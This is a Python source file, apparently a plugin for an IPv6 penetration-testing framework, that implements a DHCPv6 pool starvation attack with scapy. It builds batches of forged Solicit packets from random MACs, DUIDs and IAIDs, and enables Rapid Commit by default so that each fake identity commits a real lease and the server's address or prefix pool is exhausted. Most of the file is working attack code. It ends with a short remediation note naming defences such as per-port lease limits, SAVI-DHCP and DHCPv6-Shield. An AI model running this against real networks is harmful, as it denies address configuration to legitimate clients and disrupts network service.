"""DHCPv6 pool starvation (survey 2.4).

Root cause: a DHCPv6 server allocates addresses/prefixes per client identity (DUID +
IAID), so many distinct identities can drain its pool (RFC 8415 Sec 22; partly mitigated
by per-client lease limits). The subtlety that decides whether a flood actually exhausts
anything is the two- vs four-message exchange: a plain Solicit makes a compliant server
only *Advertise* (a tentative offer) and commit nothing until it receives a Request, so a
Solicit-only flood draws Advertises but never ties up addresses. Including the **Rapid
Commit** option (RFC 8415 Sec 18.3.1) collapses the exchange to Solicit -> Reply, and a
rapid-commit-capable server then *commits a lease per Solicit* - so each forged identity
holds a real address and the pool drains. Rapid Commit is therefore on by default here.

Against a server that does not honour Rapid Commit, this remains an Advertise-generation /
CPU / bandwidth flood (and churns tentative reservations) rather than guaranteed address
exhaustion; true exhaustion there needs the stateful Solicit->Request completion.

Build ``--num`` Solicits, each from a fresh random client identity, to the
All_DHCP_Relay_Agents_and_Servers multicast. Send the batch ``--count`` times; cap with
``--rate``.
"""
from __future__ import annotations

import random

from scapy.layers.inet import UDP
from scapy.layers.inet6 import IPv6
from scapy.layers.dhcp6 import (
    DHCP6_Solicit,
    DHCP6OptClientId,
    DHCP6OptElapsedTime,
    DHCP6OptIA_NA,
    DHCP6OptIA_PD,
    DHCP6OptRapidCommit,
    DUID_LL,
)

from ptjanus6.core import wire
from ptjanus6.core.context import AttackContext
from ptjanus6.core.plugin import AttackPlugin, PluginOption

ALL_DHCP = "ff02::1:2"
SERVER_PORT = 547
CLIENT_PORT = 546


def _rand_mac() -> str:
    return "02:" + ":".join(f"{random.randint(0, 255):02x}" for _ in range(5))


def _rand_link_local() -> str:
    return "fe80::" + ":".join(f"{random.randint(0, 0xffff):x}" for _ in range(4))


class DHCPv6Starvation(AttackPlugin):
    id = "dhcpv6-starvation"
    name = "DHCPv6 pool starvation"
    category = "dhcpv6"
    aliases = ("starvation", "dhcp-starve")
    description = (
        "Flood Solicits with many random DUIDs/IAIDs to exhaust the DHCPv6 server's "
        "address/prefix pool so real clients cannot get configuration."
    )
    survey_ref = "2.4"
    rfc_refs = ("RFC 8415 Sec 22", "RFC 9915", "RFC 9663")
    efficacy = (
        "Only bites a DHCPv6 server that leases from a bounded pool without rate-limiting or "
        "DUID validation; per-port lease caps, DHCPv6 guard/snooping and large pools blunt it, "
        "and SLAAC-only segments are unaffected."
    )
    severity = "high"
    dangerous = True
    requires_root = True

    def options(self) -> list[PluginOption]:
        return [
            PluginOption("num", "number of distinct Solicits to build per batch",
                         default=1024, type=int),
            PluginOption("no-rapid-commit", "omit the Rapid Commit option (Solicit-only "
                         "flood; draws Advertises but commits no lease on a compliant server)",
                         is_flag=True, default=False),
            PluginOption("ia-type", "identity association pool to drain (na, pd, or both)",
                         default="na", choices=["na", "pd", "both"]),
        ]

    def build(self, ctx: AttackContext) -> list:
        num = max(1, int(ctx.opt("num", 1024)))
        rapid_commit = not ctx.opt("no-rapid-commit", False)
        ia_type = ctx.opt("ia-type", "na")
        dst_mac = wire.ipv6_multicast_mac(ALL_DHCP)
        pkts = []
        for _ in range(num):
            mac = _rand_mac()
            eth = wire.ether_for(ALL_DHCP, mac, dst_mac=dst_mac)
            sol = (eth / IPv6(src=_rand_link_local(), dst=ALL_DHCP, hlim=1)
                   / UDP(sport=CLIENT_PORT, dport=SERVER_PORT)
                   / DHCP6_Solicit(trid=random.randint(0, 0xFFFFFF))
                   / DHCP6OptClientId(duid=DUID_LL(lladdr=mac)))
            if ia_type in ("na", "both"):
                sol /= DHCP6OptIA_NA(iaid=random.randint(0, 0xFFFFFFFF))
            if ia_type in ("pd", "both"):
                sol /= DHCP6OptIA_PD(iaid=random.randint(0, 0xFFFFFFFF))
            sol /= DHCP6OptElapsedTime()
            if rapid_commit:
                # RFC 8415 Sec 18.3.1: a rapid-commit-capable server replies and COMMITS a
                # lease for this identity, so each forged Solicit actually drains the pool.
                sol /= DHCP6OptRapidCommit()
            pkts.append(sol)
        return pkts

    def remediation(self) -> str:
        return (
            "Enforce per-port/per-client lease and request-rate limits (including per-client "
            "/64 IA_PD pool protection for RFC 9663 deployments), and deploy SAVI-DHCP "
            "(RFC 7513) so bindings are tied to validated ports; DHCPv6-Shield (RFC 7610) "
            "restricts where server/relay traffic is accepted. Note: RFC 9915 (STD 102) "
            "obsoletes RFC 8415 and retires IA_TA while keeping Rapid Commit."
        )
